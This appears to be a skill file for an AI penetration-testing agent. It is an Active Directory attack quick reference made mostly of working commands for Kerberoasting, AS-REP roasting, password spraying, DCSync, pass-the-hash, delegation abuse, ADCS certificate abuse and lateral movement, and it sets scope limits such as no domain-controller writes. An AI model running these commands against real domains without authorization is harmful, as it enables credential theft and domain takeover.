---
name: active-directory-attack
description: "Invoke this skill when the target runs a Windows domain environment, a domain account is in hand, or internal SMB/WinRM is reachable — domain enumeration, Kerberoast/AS-REP, delegation, ADCS, DCSync, BloodHound paths and the Exchange attack surface."
tags:
  cwe: [CWE-522, CWE-269, CWE-287]
  attack: [T1558.003, T1558.004, T1003.006, T1484, T1550.002]
  class: [active-directory, kerberos, domain, windows]
---

# Domain penetration quick reference

## Prerequisites

- A domain account (even a low-privileged one) or a compromised host; confirm the DC address and DNS (`nltest /dsgetdc:domain`).
- Record every hash/ticket **in full in a fact** (including the source host, the service and the expiry time).

## Enumeration (low noise first)

- No credentials: `nxc smb <dc>` (version/domain info), `nxc ldap <dc> -u '' -p ''` (anonymous);
- With credentials: `nxc smb <dc> -u user -p pass --users --groups --shares`;
- Domain info: `net user /domain`, `net group "Domain Admins" /domain`, `Get-ADUser -Filter *`;
- BloodHound: SharpHound collection (`-c All`) → analyze the shortest path to Domain Admins;
- Share enumeration: `nxc smb <host> -u user -p pass --shares`, focus on the GPP in SYSVOL/NETLOGON.

## Credential attacks

| Technique | Command | Notes |
|---|---|---|
| Kerberoast | `impacket-GetUserSPNs dom/user:pass -dc-ip dc -request` | Get the TGS of the SPN account → `hashcat -m 13100` |
| AS-REP | `impacket-GetNPUsers dom/ -usersfile users.txt -no-pass -format hashcat` | Accounts that need no preauthentication → `hashcat -m 18200` |
| Password spraying | `nxc smb <dc> -u users.txt -p 'Spring2026!' --continue-on-success` | Check the lockout policy first, keep it to 2-3 attempts |
| GPP | `gpp-decrypt <cpassword>` | Groups.xml in SYSVOL |
| DCSync | `impacket-secretsdump dom/admin:pass@dc` | Requires directory replication rights |
| PtH | `impacket-wmiexec -hashes :<ntlm> user@host` | Lateral movement without the plaintext |

## Delegation

- Unconstrained delegation: `impacket-findDelegation dom/user:pass -dc-ip dc`;
- Constrained delegation → abuse S4U (`impacket-getST -spn cifs/host -impersonate administrator`);
- RBCD: write `msDS-AllowedToActOnBehalfOfOtherIdentity` and then go through S4U.

## ADCS (certificate services)

- `certipy find -u user@dom -p pass -dc-ip dc -vulnerable`;
- ESC1: the template lets the requester specify the SAN + client authentication → request an administrator certificate;
- ESC8: HTTP relay → `certipy relay`;
- Certificate obtained: `certipy auth -pfx admin.pfx` to exchange it for a TGT.

## Exchange / mail

- Fingerprint `/autodiscover/autodiscover.xml`, `/owa/`, `/ecp/`, `/mapi/`;
- ProxyLogon/ProxyShell-type vulnerabilities get only **version + behavior** double verification, no direct exploit chain;
- Mailbox enumeration goes through the authentication differences between OWA and EWS (watch the lockout).

## Lateral movement and persistence (demonstration level)

- WinRM: `nxc winrm <host> -u user -p pass -x whoami`;
- SMB exec: `impacket-psexec/smbexec`;
- Persistence is only recorded as a fact that it is feasible (scheduled task/service registration), **not actually deployed**.

## Evidence and boundaries

- Record for every path: start host/account → technique → end privilege, forming a reviewable chain;
- **Perform no write operation** on the domain controller; DCSync exports only the necessary account hashes (minimal set);
- Stop before triggering a lockout (a locked account alerts the defender), write it into a fact for the decision.
